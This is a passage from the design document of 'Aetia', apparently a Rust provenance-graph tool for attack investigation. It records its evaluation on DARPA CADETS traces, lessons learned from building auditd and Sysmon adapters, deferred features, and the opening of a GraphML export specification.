`bench/baselines/quick.json` is blessed from `aetia bench all --quick`, so a
`build` run does not match it. `UPDATE_BASELINE` is honoured only as `1` or
`true`: testing for the variable's presence made `UPDATE_BASELINE=0` bless,
rewriting the gate's own reference and exiting zero.

The platform question is recorded above, under the CI subsection; it is not
restated here.

## 10. Real CADETS E3 Gate

Development proceeds fixture-first; the real run is a documented manual gate,
never part of CI.

**Status: both halves of this gate have been executed.** The ingest half ran on
2026-11-30 at commit `61d1606`, over the whole `ta1-cadets-e3-official` topic —
all three Avro files, 3.17 GB, read as one logical trace. The numbers are
published in `docs/e3-run.md`, which is where §5 of Appendix A requires them,
against that commit and naming every input, and summarised in `README.md`. In
summary: 13,911,713 records, 503,726 nodes, 6,336,441 edges, zero malformed
records on either pass, zero kind conflicts, and a complete read, so `--strict`
would have passed. Appendix A §4's motivating query returned `complete: false`
with eleven severed frontiers, all carrying the same reason —
`EVENT_CREATE_OBJECT on Pipe`, a modelling gap that attributed severance then
and, on CDM18, no longer does (§6) — and no damaged input anywhere in the
answer.

**The fourth checklist item, ground-truth evaluation, has now been executed.**
It ran on 2026-12-05 against a binary from commit `0bba8b7`, the three Avro
inputs rebuilt as one logical trace at **format 6** with the default collapse:
**503,726 nodes, 1,761,817 edges, 159,871,472 bytes**, `read: complete`, zero
malformed records on either pass. The node count is the ingest half's exactly,
two format bumps later, and all three figures match §5's deduplicated column —
which is what §5's byte-identical-build guarantee predicts from the same three
inputs, though only those three figures were compared, not the bytes.

The result, from `aetia eval --snapshot <rebuilt> --labels eval/cadets-e3.json`:

| scenario | outcome |
|---|---|
| 3.1 — **the 1 of 4 scenarios** evaluated | labelled-entity recall **7 of 7**, result size 7,301 nodes; 0 present labels unresolved, 0 malformed |
| 3.8 | `NOT EVALUATED`: anchor `"path:/tmp/grain"` matches no node in this graph |
| 3.13 | `NOT EVALUATED`: anchor `"path:/tmp/XIM"` matches no node in this graph |
| 3.14 | `NOT EVALUATED`: anchor `"path:/tmp/done.so"` matches no node in this graph |
| aggregate | 4 scenarios — **1 evaluated, 3 `NOT EVALUATED`** — and **exit 1**, per the exit rule: any `AnchorFailed` scenario is non-zero |

**§3.1's result size cross-checks against a figure already in this document.**
§5 measures `why path:/tmp/vUgefal` at 7,296 nodes on a deduplicated format 6
build of these same three inputs, and §3.1's anchors are that `why` unioned with
`descendants` on the same path — so the union's 7,301 is that closure plus the
five nodes the forward anchor adds. The two numbers come from two separately
executed runs rather than from one controlled comparison, which is what makes
them a cross-check and not a measurement of the union's composition.

**The item closes as *executed*, not as *passed*.** It ran, and it reported
truthfully; what it reported is that this dataset supports 1 of the 4 scenarios
the label file transcribes. `7 of 7` is a true figure for §3.1 and covers 7 of
the 36 committed entities; it is never to be stated without **1 of 4 scenarios**
beside it, here or anywhere. Exit 1 is the specified behaviour rather than a
failure of the machinery, and §9 carries the diagnosis — the three anchor paths
are absent from the published trace itself, which is a property of the dataset
and not of Aetia or of the transcription — together with the permanent
consequence. The label schema has since gained `coverage`, by which a scenario
declares itself outside a dataset's coverage (§9, `schema_version` 2), and the
committed label file **now uses it** for those three.

**That changes what a re-run reports, and changes no figure.** The run recorded
above is the run that happened: against the label file as it stood at
`0bba8b7`, three scenarios reported `NOT EVALUATED` and the command exited 1,
and that record is not revised. Against the label file as it stands now, the
same snapshot yields `scenarios: 4 (1 evaluated, 0 NOT EVALUATED, 3 NOT
COVERED)` — still **1 of 4 scenarios** — the three named by id, the same
`7 of 7` over the same 7,301 nodes, the same statement that this run is not a
result, and exit **0**. The figure,
its denominators and its scenario count are identical; what the declaration
removed is a standing failure that would have masked a real one, and §9 records
the per-anchor verification that entitled it.

The prediction this section made before the run held exactly: all seven anchors
are `path:` selectors under `/tmp`, four backward and three forward, and a
scenario whose anchor path is absent reports `NOT EVALUATED` by name and exits
non-zero rather than scoring zero. Three did.

**Re-running this gate means rebuilding, not reopening.** The snapshot the
ingest half produced is a format 4 file and no current binary can open it; the
break is forward-only (§5), there is no converter and none is planned, since
snapshots are regenerable build artifacts. What a re-run requires is therefore
the **three Avro inputs**, not a snapshot: re-run Appendix A §2 against
`ta1-cadets-e3-official.bin`, `.bin.1` and `.bin.2` in that order, then carry on
from Appendix A §3. Budget for it accordingly, and re-measure rather than
carrying a figure forward: a size stated against an older commit describes a
file this binary cannot produce, whether or not the bump happened to change it
(§5 records one that did not). **The two halves want different builds**, and
only one of them is a preference: `--no-dedupe` is required to reproduce the
ingest half's 6,336,441 edges, because that run predates the default collapse,
while the evaluation half is build-independent and was run on the default build
for the reason §9 gives.

The CADETS CDM18 adapter and `aetia build` exist, so this gate is executable
rather than aspirational. **Appendix A** at the end of this document is the
runbook: how to obtain the data, how to build and inspect a snapshot, how to
read the ingest summary, and what the adapter's known limits are. Those limits
— process subjects only, bookkeeping events excluded, paths sourced from events
rather than file objects — bound what any resulting figure can claim.

Appendix A defines the checklist: full ingest of the trace, `IngestReport`
captured, graph statistics recorded, ground-truth evaluation executed, and the
resulting numbers published against the exact commit hash that produced them.
All five items are now **executed**: the fourth on 2026-12-05 at `0bba8b7`, and
the fifth by this section, `docs/e3-run.md` and the status table in
`docs/usage.md`.
*Executed* is the strongest word any of them earns: this document does not
record the existence of machinery as the satisfaction of a gate, and it does not
record a gate's having run as a verdict on what it measured.

No figure derived from fixtures may be presented as a CADETS result. That
restriction is not lifted by the runs above: the figures in `docs/e3-run.md`,
and those `README.md` summarises from it, are from the real trace and name the
commit that produced them, which is the only way a CADETS result may be stated.

**The ban on stating an evaluation figure is lifted, because its condition is
satisfied, and what replaces it is a scope requirement.** An evaluation figure
may now be stated — the recall fraction and the result size — **only** with its
**scenario count** and its **denominators** beside it, in prose, in a table and
in any quotation of it: `7 of 7` is accompanied by `1 of 4 scenarios` every
time, or it is not stated. Alone it reads as a verdict on Aetia's retrieval on
E3, and that overclaim arrives by omission rather than by assertion, which is
why the requirement is on the figure and not on the author's intent. **The
reachability reading remains a reading**: it is a judgement about the
ground-truth report rather than a measurement of the graph, §9 states the
category and no count of it, and the run did not change that — it evaluated
none of the three scenarios the reading bears on.

**Appendix C defines a second manual gate** of the same kind, for the auditd
adapter over a locally produced capture. Its assertion is conservation rather
than evaluation — every input line accounted for, with no residue — which is a
property synthetic fixtures cannot provide. **That gate has been executed**, and
C.7 records its result; both of this project's two manual gates have now run. It
is likewise never part of CI, because the capture is private and uncommitted.

## 11. Post-v0.1 Checkpoints

Deliberately excluded from v0.1. Each requires its own design pass.

- Query language.
- **Precision, in any form, under any name, including precision@k** — and with
  it any ranking of results that would make precision@k definable. This is a
  deferral with a reason rather than an omission: §9 records why the figure
  cannot be computed from this ground truth at all, since the labels name only
  what the report recorded and an unlabelled entity in the closure is unlabelled
  rather than wrong. Reviving it needs a labelled set with a defensible negative
  class, or a ranking whose ordering means something, and either is its own
  design pass with its own argument. **Nobody should add it as the correction of
  an oversight.** It was refused.
- **A total absence in the label schema, as distinct from the per-scenario
  absence that shipped.** `outcome: absent` asserts the narrower thing: that
  *this* scenario's closure does not contain the entity. The scorer confirms an
  absence whenever no matching node lies inside the closure, so a node that
  exists in the graph but outside it is confirmed absent, and §9 records what
  that does and does not prove. What is deferred is the **stronger** assertion —
  that nothing matching the selector exists anywhere in the trace — which the
  scorer cannot express today and a `note` cannot supply, because the code does
  not read notes. It needs its own design pass rather than a flag: the two
  assertions have different evidence, different failure modes and different
  denominators, and a label file that mixed them silently would make a
  closure-scoped pass read as the stronger claim. Related and also open: a label
  for the pre-existing entity a failed operation targeted, which is why
  `role: target` is defined and unused.

  Separately from that deferral, the per-scenario absence that **did** ship has
  run on real data once, on E5 (`e5-run.md`), in its weaker arm: an address that
  matched nothing. §9 records why E3 cannot make either. A label that resolves and
  is outside its scenario's closure is still untested on real data.
- ATLAS adapter; further DARPA TC datasets including E5. The CADETS adapter
  now reads **CDM20**, the version E5 ships (Appendix A), and has been run over
  24 of the 122 files of E5 CADETS, with both of its attacks evaluated
  (`docs/e5-run.md`).
- PyO3 Python bindings over the stabilized Rust API.
- Live and streaming telemetry adapters: tailing a running auditd, Sysmon,
  Falco, Tetragon. The auditd adapter in Appendix C reads a completed log file,
  as the CADETS adapter does. Following a growing auditd file shipped later,
  as a polling tail (`limitations.md`), and so has reading one pushed over a
  pipe (§5); no socket or daemon source exists.
- Wider auditd coverage: the `ausearch` and `auparse` formats, and syscall
  tables for architectures other than x86_64. **uid** privilege transitions
  were on this list and have shipped: `setuid`, `setreuid` and `setresuid` map
  to `RunsAs` from the new effective user, per C.4. The **gid** half
  waited on a node kind and has since shipped as well: `NodeKind` gained
  `Group`, the snapshot moved to format 8, and `setgid`, `setregid` and
  `setresgid` map to `RunsAsGroup` from the new effective group, per C.4.
  Until then they were recognised and named unrepresentable, because the enum
  was closed and persisted with `User` and no group.
  A bounded (`--limit`) auditd build of a log read once was on this list and
  has shipped: the cap means framed lines on both of the adapter's paths, and a
  cap that cuts the input marks the snapshot a partial read while one the input
  never reaches does not. What it does NOT do is round the cap to a group
  boundary: the group open where the cap lands is flushed from the lines it
  got, which `limitations.md` records. The report says which case it is — a cap
  inside a group or one on a boundary — decided at open by comparing the serial
  at the cap with the serial after it, so a bounded run's `damaged` count is
  comparable with an unbounded one's. A stream cannot answer that without
  blocking for a line that may never arrive, and reports neither case.
- ~~Sysmon/EVTX, gated on the no-new-dependency decision.~~ **Resolved:** the
  Sysmon adapter shipped (Appendix D). The gate was resolved by applying the
  rule §3 already held, not by waiving it: a binary structured format gets a
  parser and line-oriented text does not, as `apache-avro` is taken for CDM and
  nothing for auditd. EVTX is chunked binary XML with templates and
  substitution arrays, so it takes `evtx`; the alternatives were an exported
  XML or JSON file, whose fidelity depends on export flags the adapter never
  sees, and a hand-rolled parser, where a bug is a silently wrong graph. What
  stays deferred is the rest of Sysmon: live reading, and the event IDs
  Appendix D.5 declares unsupported, each with its reason.
- Graph reduction: CPR-style merging and redundant-dependency elimination.
  Duplicate-edge collapse has shipped, and is now what `aetia build` does by
  default (§5), and is not this: it discards nothing, since every
  `source_offset` survives and edges that
  differ in time are never merged. CPR merging and redundant-dependency
  elimination both discard causal structure on the argument that it is
  recoverable or uninteresting, so that the shipped technique discarded nothing
  is no license for either, and each would need its own argument. **Both remain
  deferred**, and the decision below does not touch them.

  **The default was the deferred decision, and it has been taken.** This entry
  used to say that making the collapse the default was a separate, later
  decision. The evidence it was deferred to now exists, measured on the full E3
  trace at commit `55ed477` and tabulated in §5: 72% fewer edges, a snapshot 45%
  smaller, and every answer identical down to the element-wise source-offset
  multiset — same nodes, same roots, same severed frontiers, same `complete`.
  Three things made it takeable rather than merely attractive. The saving is
  measured, not projected. Answer equality is pinned by tests over all seven
  scenario fixtures, a doubled trace, a mixed graph across five query shapes,
  the auditd adapter at one copy and two, and a truncated read (§8). And since
  `FORMAT_VERSION` 6 the snapshot **says which build produced it**, so a
  collapsed build is no longer indistinguishable from a plain one and
  `duplicate_edges` exceeding `edges` is explained rather than suspicious. The
  cost — §5's duplicate volume is no longer visible in a default build's
  stored-edge count — is recorded in §5 beside the figure, and `--no-dedupe`
  recovers the pre-collapse graph from the same inputs.
- Entity-version materialization as a builder option, behind the existing query
  API.
- Incremental, mutable, or streaming snapshots; alternate storage engines
  behind the `Graph` abstraction.
- Export to GraphML, Neo4j, Kuzu, Arrow/Parquet as interchange targets. **One
  target is served, for a query answer only:** `--format graphml` writes a
  closure or a route (§13). A whole-snapshot export remains unstarted, and so do
  the other three targets.
- Visualization.
- `count_paths` and k-path enumeration, with documented multiplicity semantics.

No database, graph framework, async runtime, or generic storage trait is to be
introduced during v0.1 implementation.

---

## 12. What a second adapter proved

A Linux auditd adapter was written as a test of the substrate, not for syscall
coverage. auditd is the harshest reader available at no new dependency: it is
line-oriented, so one logical event spans several lines; it has no schema, only
string-keyed fields; and it carries **no entity identifiers at all**, so every
`EntityId` is synthesised, where CDM hands the CADETS adapter a uuid per entity.
Appendix C is that adapter; this section is what building it established about §4
and §5. Each claim names its evidence, and each stops where the evidence does.

### 12.0 The false-dependency guarantee survives, and the time filter is what carries it

§2 and §6 claim that a traversal respects time, so a process that wrote a file
before reading a secret did not leak the secret into the file.
`crates/aetia-query/tests/auditd_false_dependency.rs` builds a graph from the
auditd fixture and **walks it**. `ancestors` from `/var/tmp/payload` at its
default observation time returns the writing process and that process's
executable, and does not return `/var/lib/secret`. The control, starting at the
process with the bound at `Timestamp(i64::MAX)`, does return the secret — so the
secret is present in the graph and reachable, and only time excludes it.

The strongest evidence is a duplicate name in a kill list. Breaking the time
comparison in `Graph::incoming`, the `partition_point` that §6's bound compiles
to, kills 16 tests across the workspace, and
`a_read_after_the_write_is_not_an_ancestor_of_what_was_written` appears **twice**
among them: once for the CDM fixture, once for the auditd one. The same property,
independently expressed over two structurally unalike telemetry formats, fails
together when the substrate's time filter breaks. That is the difference between
a guarantee and a coincidence.

**State the mechanism precisely, because the obvious phrasing is wrong.** The
guarantee is not "edges are filtered by the query's observation time". It is that
**each hop tightens the bound to the edge just traversed** — the
`push (e.src, e.ts)` in §6's traversal. Moving the *starting* bound to
`Timestamp(i64::MAX)` does not make the first test fail and cannot: the `Write`
edge at t=200 caps the process's bound at 200, so the read at t=300 stays
excluded whatever bound the query began with. The control differs only because it
starts *at* the process, where the bound really is unconstrained. All three
adapters' tests have this shape, so all three were always sound — but a reader
told only "filtered by observation time" would predict a failure that does not
exist.

Sysmon's version is `sysmon_false_dependency.rs`, and the shape had to change
to get there. That adapter maps event ids 1, 2, 3 and 11 only, so it has no file
read to place after the write. It has `Accept`, which runs endpoint → process,
and that is the same structure: an edge INTO the writing process, arriving
after the write, whose source must not become an ancestor of what was written.
Translating the property was the point — a third adapter testable only by
reproducing another's event list would be no independent evidence. It drives
`map_record` over records built in the test rather than a `.evtx` file, since it
is about edges and not about the container; nothing between a record and an edge
is skipped, and the container parser cannot affect a property about edges and
timestamps.

Two details make the test non-circular, and any further adapter's version needs
both. The process node is found by `nodes_by_pid`, asserted to match exactly
one node, rather than by following any edge of its own graph: finding the
traversal target *through* an edge could mask the edge defect the test exists
to detect. And the three find their nodes by different means, which is itself
evidence that the tests are independent — the CDM fixtures use constant
`EntityId`s and look nodes up by id, the auditd adapter synthesises ids by
hashing and must look them up by path, and the Sysmon endpoint has neither a
path nor a stable id, so it is found by scanning for its node kind. Three
adapters, three lookups, and no shared helper a single defect could fool.

### 12.1 `Source` was CADETS-shaped, and a second adapter is what proved it

Anticipating a seam is not the same as having one. `aetia_cli::build` called three
methods that are not on the trait at all — `CadetsSource::open_limited`,
`index_counts`, `index_unsupported_reasons` — and the CLI already carried a
`--source` flag documented "Which adapter to use" behind which the only thing
standing was `if source != "cadets" { Err(...) }`, a string compared against one
literal. What proved the difference was writing a second adapter, not reviewing
the first.

The resolution is not to widen the trait. The source-generic tail — drive events
into the builder, freeze, write the snapshot, render the shared summary — is
factored into functions generic over `S: Source`, while each adapter's pre-flight
and its own counts stay in its own arm. CADETS has a two-pass index; auditd has
line and group conservation counts. Neither belongs in the trait, and widening
`Source` to hold one adapter's idea of a pre-flight is how a seam becomes a hole.

Measured, not asserted. Method: non-blank, non-comment lines from a signature to
its column-zero closing brace, `#[cfg(test)]` excluded. The pre-split figures are
at commit `7934357` and the post-split ones at `e09af1a`, both read from
`git show`, so either can be reproduced.

| `aetia-cli`'s build path | code lines |
|---|---|
| the single `build` before the split | 118 |
| of which was genuinely generic, and became the extracted tail | 46–59 (39–50%); see below |
| after the split: shared | 110 |
| after the split: CADETS-specific | 75 |
| after the split: auditd-specific | 70 |
| after the split: dispatch | 13 |

Every row but one is a whole function and reproduces exactly under the method
above. **The second row is given as a range because the method does not
determine it.** It is a subset of one function, not a function, and the
pre-split summary was a single 46-line `write!` whose generic parts (the `wrote`
and `nodes`/`edges` lines, the two `kind_breakdown` calls, the twelve graph-report
arguments) and CADETS-specific parts (the `pass one` format lines and their six
`index.*` arguments) interleave inside one macro invocation. Thirteen generic
lines sit outside it; attributing the macro one way or the other moves the total
between 46 and 59. A precise figure here would be a number its own stated method
cannot produce, which is the failure this section is measuring in other people's
code.

Between two-fifths and half of what read as adapter-neutral CLI code was
genuinely generic; the rest was CADETS pre-flight wearing generic clothes. The
complement is the argument against widening, and it does not depend on that
range: 145 of 268 lines remain adapter-specific, and almost all of that is
pre-flight and each adapter's own counts — exactly the things that differ
between a two-pass Avro container and a single-pass text log.

**The sharpest figure: of the auditd arm's 70 code lines, exactly three drive the
source** — `open`, `ingest_and_write`, `counts`. Twelve are the two flag refusals,
seven the signature, and the remainder is the adapter's own reporting. A second,
structurally unlike adapter cost **three lines of driving**: the generic tail is
real rather than generic-looking. What would change the answer is **a third
adapter needing the gap/damage distinction inside the graph report itself**, which
would be the first real pressure on the model. Until then the trait is adequate,
not merely untested.

### 12.2 The drop taxonomy survives a second telemetry shape

It does, and it was load-bearing immediately. §5's gap/damage distinction decided
real cases on first contact with real data, and measurement rather than reasoning
is what applied it correctly:

- Of 290 `connect` calls, **195 name a unix-family sockaddr**. The original design
  called every non-INET sockaddr a gap. A unix connect is a real IPC flow for
  which §4 then had no node kind, so one that reached the kernel lost an edge and
  was damage; a gap would have told a reader nothing was lost.

  **Format 10 closed this**: §4 now carries `UnixSocket` and `ConnectUnix`, so a
  named unix connect is an edge rather than a loss. The reasoning above is kept
  because it is the record of how the taxonomy decided the case correctly while
  the model could not hold it — and because the taxonomy, not the node kind, is
  what this section is about. Two narrower cases remain damage: a sockaddr that
  named nothing (autobound or unnamed, which has no identity to issue), and any
  other non-INET family.

  **The effect on the capture's figures is NOT yet measured.** C.7 has not been
  re-run since format 10, so what the damage count becomes is an expectation and
  not a reading: the unix-family connects should move out of damage and appear as
  `ConnectUnix` edges, less however many of the 195 named nothing — a number this
  project does not have, because it was never broken out. No figure below has
  been changed on the strength of that expectation.
- **116 of 411** `O_CREAT` opens created nothing — the `PATH` record says
  `nametype=NORMAL` — so gating a `Create` edge on the flag alone would have
  invented 116 edges. The 295 that did create are exactly the `Create 295` the
  build summary reports, which is the check on the figure. Measured on
  serial-**merged** groups the same ratio reads 103 of 411 with 308 creating,
  and that basis matches neither the adapter's grouping (C.1) nor its edge
  count. Gating `Create` on `O_CREAT` **and** `nametype=CREATE` is more
  justified at 116 than it was at 103, not less.
- **8 of 290** connects audit as `success=no exit=-115` (`EINPROGRESS`) while the
  connection proceeds. Those are real edges that a naive failed-syscall gap drops.
- A `USER_AUTH … res=failed` produced a `RunsAs` edge until the inner `msg` was
  parsed: a refused authentication asserted as a session.

The taxonomy's shape held. What it needed was measurement to apply correctly.

### 12.3 `EntityId` holds when identity is synthesised, with one measured caveat

It holds, and the honest statement of *why* is two properties rather than one.
`hash128` incorporates its domain, pinned by test, and the production methods
pass **distinct** domains. That separation is **load-bearing today**, not
defence in depth: two of those methods can be made to produce identical key
parts through the public API alone. `Identities::file(None, None, "ABCD")`
hashes `("path", [b"ABCD"])` — one part, four bytes — and
`Identities::user(auid)` hashes `("user", [&auid.to_be_bytes()])`, also one part
of four bytes; for `auid == 0x4142_4344` (1,094,861,636, an ordinary `u32`) those
four bytes *are* `b"ABCD"`. Both methods are `pub` and both halves are reachable
from input: `map_user` accepts any `auid` that fits in `u32`, and the path-only
branch is taken by any `NORMAL`/`CREATE` `PATH` record without `dev`/`inode`. So
for a capture carrying that `auid` and such a record named `ABCD`, the domain
string is the only thing keeping a `User` node and a `File` node apart — one
domain over from the process-and-user merge that
`the_domain_string_participates_in_the_hash` exists to prevent.

An earlier draft of this section claimed the opposite: that the distinct domains
were unpinnable through the public API because no two production methods could
be made to collide, and therefore currently redundant. The claim was true of the
tests then in place — `four_representative_entities_do_not_collide`,
`an_inode_keyed_file_and_a_path_keyed_file_do_not_collide` and
`endpoints_and_users_are_keyed_by_their_natural_identity` pass with domain
separation removed entirely, because their inputs differ in structure as well as
domain, verified by mutation — and false of the API.
`the_domain_is_the_only_thing_separating_a_path_keyed_file_from_a_user` is the
four-line test that closes the gap the old claim asserted could not be closed.

**The caveat is order dependence, measured rather than assumed.** Attributing a
damaged group calls `lost()`, which calls `Identities::process`, which inserts the
pid into `seen`. A damaged group therefore marks its pid *observed*, so a later
`note_spawn` of that pid reads as reuse, advances a generation, and synthesises a
different `EntityId` than it otherwise would. Where the damaged group is a pid's
first sighting and that pid is later cloned, the severance attaches to a node the
real process never becomes: incompleteness reported at a phantom no query would
visit. On the measured capture **4 of 102 generations (3.9%)** come from a pid
first marked by a `lost()` attribution rather than by a mapped edge, so the
published `pid generations` counter is substantially real reuse. The behaviour is
left as it is: it is pre-existing in every `lost()` caller, and a fix would have
to change the identity model for all of them at once.

### 12.4 The model does not need widening; the report did

The gap/damage distinction already reaches the graph correctly, through `touched`
being empty or not: a gap attributes nothing and severs nothing, damage attributes
with a `Severed` direction. What was lossy is the *report*. Both classes travel as
`SourceError::UnsupportedRecord`, the only variant that carries `Attribution`, so
`IngestReport.events_unsupported` would read **3,495** on the measured capture,
conflating **2,829** bookkeeping drops with **666** real damages at better than
four to one. That is a reporting defect, not a model defect, and the fix needs no
`SourceError` discriminant and no trait change: the adapter's own counts are
printed beside the `IngestReport`, and the split stays adapter-private as §5
intends.

A truncated read is the other side of this ruling, and it went the other way:
into the shared report, as §5's `truncated` flag. What this section keeps
adapter-private is adapter **vocabulary** — `SrcSinkObject` and
`EVENT_OPEN on File` are CADETS nouns, meaningless to auditd, and a shared
report carrying them would be a CADETS-shaped hole in a reusable seam.
Truncation is not vocabulary; it is a statement about whether **this graph is
complete**, which is a property of the graph and not of the adapter that filled
it. The precedent is `severed_nodes`, also derived from adapter drops and also
persisted, so that `inspect` can report completeness in O(1) long after the
build. Widening the report and leaving the model alone is what this section's
own title prescribes.

### 12.5 Findings about how to test this system

Not observations about auditd — what the next contributor needs before adding a
third adapter.

**Mutation testing proves that your tests detect changes to your code. It cannot
tell you that your tests describe the wrong input.** Only real data does. This
adapter spent four tasks, three mutation-driven reviews and 83 green tests unable
to read `log_format = ENRICHED`, the format auditd 3.x emits by default: every
fixture was RAW, so `nametype` returned `NORMAL<0x1d>OUID="root"` and never
equalled `NORMAL` or `CREATE` — **every open and exec group lost its file** — and
`saddr` never decoded — **all 290 connects became malformed**. The guard is an
*equivalence* assertion rather than a parse test: the clean trace exists in both
formats and the tests assert they are indistinguishable. It passed on the first
run with deliberately wrong enriched tails in the fixture, so it also pins that
raw fields keep winning, which is what the whole fix depends on.

**Where a value has a unit, render the unit.** The adapter built timestamps in
milliseconds while §4 documents `Timestamp` as nanoseconds, so every auditd graph
reported every event as 29 minutes after the Unix epoch and `--at <RFC 3339>` was
silently ineffective. **Not one test in the suite could have caught it, even in
principle:** every auditd test asserts relative ordering or a raw integer, and a
uniform scale error is invariant under both — fixtures, conservation counts, the
time-respecting walk and the RAW/ENRICHED equivalence all pass identically at any
scale. What caught it was a reviewer reading §4 against the adapter's arithmetic.
The lesson is in the fix: the summary renders its timestamp range as an RFC 3339
date rather than a bare integer, because a date is self-checking and an integer
with no unit is unfalsifiable at a glance. A wrong scale says `1970-` the first
time anyone looks.

**A green test proves only that the thing it measures is as expected, and the
expensive errors are in what gets measured.** The first auditd false-dependency
test asserted the *shape of the events* — write before read, one process both
sides, two distinct files — and called the property proved. That measures the
fixture, not the substrate: it never ran a walk. It is the ENRICHED failure one
level up, and §12.0 has its present form because of it.

**A suite can be green, thorough-looking, and silent about the property you are
relying on it for.** The CLI's build tests looked like they pinned the summary
output. They did not: the `line()` helper is prefix-based and order-blind and all
ten golden files are query renderings, so **not one byte of a build summary was
pinned anywhere.** A mutation that moved a whole block of the summary above
another passed the suite, as did one that changed inner spacing. The §12.1
refactor was byte-identical anyway — verified by building the previous commit in a
worktree and diffing stdout, stderr and exit status over 28 input-and-flag cases
— but the regression test for that fact had never existed.

**A fix belongs to the defect class, not to the arm the mutation was run on.**
That fix pinned the CADETS summary and left the auditd one with the same
prefix-based, order-blind probes it had before, and the same two mutations —
reorder the blocks, respace a label — went on passing for another whole round on
the arm nobody had mutated. Both arms are now pinned byte for byte
(`CADETS_SUMMARY_TAIL`, `AUDITD_SUMMARY_TAIL`), and the first question to ask of
any defect this suite finds is which other arm has it. The same reading found
the missing `\` continuation that had broken the CADETS note's wrapping in every
summary the project has ever printed: a whole-text assertion sees that, and a
reader does not — the Task 7 round read straight past it and pinned it as
expected output.

### What a third adapter does to this argument

The Sysmon adapter (Appendix D) is a third structurally distinct source, and it
**qualifies** this section's argument more than it strengthens it. It does not
count as a third independent confirmation, for three reasons.

It did not need the model or `Source` to move. `aetia-model`, `aetia-graph` and
`aetia-query` are byte-identical on the branch that added it. That is consistent
with §12.1 and §12.4, and it is the cheap half of the test: it shows the seam
was not CADETS-shaped any more, not that it would survive a source that
strains it.

The identity it strains least is the one §12.3 measured as hardest. The source
hands the adapter a real unique key for processes (`ProcessGuid`, save the
all-zero one it writes for a process it cannot identify), so process
identity is the CADETS case again and not the auditd one. Files, users and
endpoints are synthesised from names, and the only weak key is an endpoint
with no usable port.

And its evidence is thin. It has one real file of 50 records, the logs of three
machines set up for the purpose, and a reader otherwise tested over generated files. §12.0's
non-circular false-dependency test has since been repeated for it, over records
built in the test, in `crates/aetia-query/tests/sysmon_false_dependency.rs`.
Breaking the time comparison fails it along with the other two. So the time
filter is shown over three formats, the third of them without a real trace.

What it did add to the testing findings is §12.5's point restated: the failure
that matters is the one that fires no counter. A wrong JSON pointer reads
`None` forever (Appendix D.5, and limit 1), and it is why two event IDs were cut
rather than guessed.

---

## 13. GraphML export: a query answer as an interface

`aetia why`, `ancestors`, `descendants`, `impact` and `path` accept
`--format graphml`, which writes one GraphML document describing the answer the
query just computed. This section is what that document is and why. The
renderer is `crates/aetia-cli/src/render/graphml.rs`; where this section and
that file disagree, one of them is a defect.

### 13.1 What it is, and what it is not

**It is an interface.** That sentence decides everything below, because the
project already has a graph output that is explicitly not one: the doc comment
on `render_dot_subgraph` in `render/dot.rs` (lines 13-14) reads "Graphviz output
for eyeballing a result. No stability guarantee: this is a picture, not an
interface." GraphML is the opposite claim, so it has:

- a document version of its own, moved only for its own reasons (13.3);
- typed `<key>` declarations, so a consumer reads values rather than guesses;
- byte-stable output for a given answer, pinned by golden files (13.8);
- no collapse for legibility (13.4.6), because a consumer must see what the
  snapshot holds, not what reads well in a picture;
- every statement of incompleteness the answer carries, since an answer
  presented as whole when it is not is the one failure this project treats as a
  defect rather than a limitation.

**It is not** a whole-snapshot export. §11 lists GraphML, Neo4j, Kuzu and
Arrow/Parquet as interchange targets for the graph; this covers a *closure* (or
a route), which the query's budgets bound and which is what a person loads into
a viewer. A whole-snapshot `aetia export` remains unstarted and is not blocked
or committed to by this work. It is also not a replacement for the DOT renderer.
Both stay: DOT is for looking at, GraphML is for loading.

### 13.2 Surface

`cli::Format` gained a `Graphml` variant, which clap renders as `graphml`. The
five query subcommands already shared that enum, so no subcommand signature
changed, and `inspect` and `eval` are untouched (they take `InspectFormat`).
Nothing changed in `aetia-graph`, `aetia-model` or `aetia-query`: the renderer
reads what `Subgraph`, `PathAnswer` and `EdgeView` already expose.

The renderer works at two levels:

```rust
pub fn graphml_subgraph(g, sg, kind, selector, index, replaced: &mut u64) -> String; // one <graph>
pub fn graphml_path(g, q, a, index, replaced: &mut u64) -> String;                   // one <graph>
pub fn wrap_graphml_graphs(graphs: Vec<String>, replaced: u64) -> String;            // one document
pub fn render_graphml_subgraph(g, sg, kind, selector) -> String;                     // one answer, wrapped
pub fn render_graphml_path(g, q, a) -> String;                                       // one answer, wrapped
```

The split exists because **two `<graphml>` documents concatenated are not an XML
document**, and `query_cmd.rs` loops over every entity a selector matched. DOT
can concatenate safely precisely because it is not an interface. GraphML
therefore does what JSON does: it accumulates per-result fragments and wraps
exactly once per invocation, which is why `subgraph_json` and `wrap_json_results`
are two functions and not one. GraphML permits several `<graph>` children in one
document, so match *n* becomes `<graph id="gn">`. The fragments are wrapped
once, at the dispatch site in `query_cmd.rs`.

`path` always produces exactly one `<graph>` (`g0`), whatever the outcome and
however many entities each selector matched; it keeps the best route over
every `(from, to)` pair, as the other formats do.

### 13.3 Versioning, and the seventh document

The document carries `export_schema_version`, currently **6**, in every
`<graph>`. It is independent of the other six versions, which takes the project
from six independently versioned documents to **seven**: the snapshot format
(12), and the query (9), inspect (10), bench (3), eval (4) and label-file (3)
documents, and this one. Adding it moved none of the other six, and the golden
files for the text, JSON and DOT renderers did not change.

**What moved it to 2, to 3, to 4, to 5, and then to 6.** For the first two, the
`unrepresentable_keys` key of 13.5, declared first for `node` and `edge`, then for `graph` as well once the graph’s
own data proved able to carry an alteration that no element owned. A reader of
an earlier version meets keys it does not know and a datum it will not find,
which is what a version is for. The three GraphML golden documents moved with
each bump, by the declarations, the version number and the `<desc>`; the text,
JSON and DOT goldens moved with neither, because none of the other six
documents did. Version 6 added the `names` and `programs` node keys. Version 5 added the `host` node key and the `host_filter` graph key.
Version 4 added the `verified` graph key. The query document
moved for the same fact in the same change, and for its own reason: each has
readers who never see the other.

**The alternative, refused:** declaring the query document's version and moving
with it. A GraphML reader would then face a version bump for a change to a JSON
document it never parses, which `CONTRIBUTING.md` forbids in terms — "never bump
one without a reason specific to it".

### 13.4 The document

#### 13.4.1 Skeleton

```xml
<?xml version="1.0" encoding="UTF-8"?>
<graphml xmlns="http://graphml.graphdrawing.org/xmlns">
  <desc>...the edge-set caveat...</desc>
  <key id="d_..." for="graph|node|edge" attr.name="..." attr.type="..."/>   <!-- all of them, graph, node, edge -->
  <graph id="g0" edgedefault="directed">
    <data key="d_...">...</data>                                            <!-- graph-level -->
    <node id="g0_n103"> <data key="d_..."/>... </node>
    <edge id="g0_e4471" source="g0_n103" target="g0_n88"> <data key="d_..."/>... </edge>
  </graph>
</graphml>
```

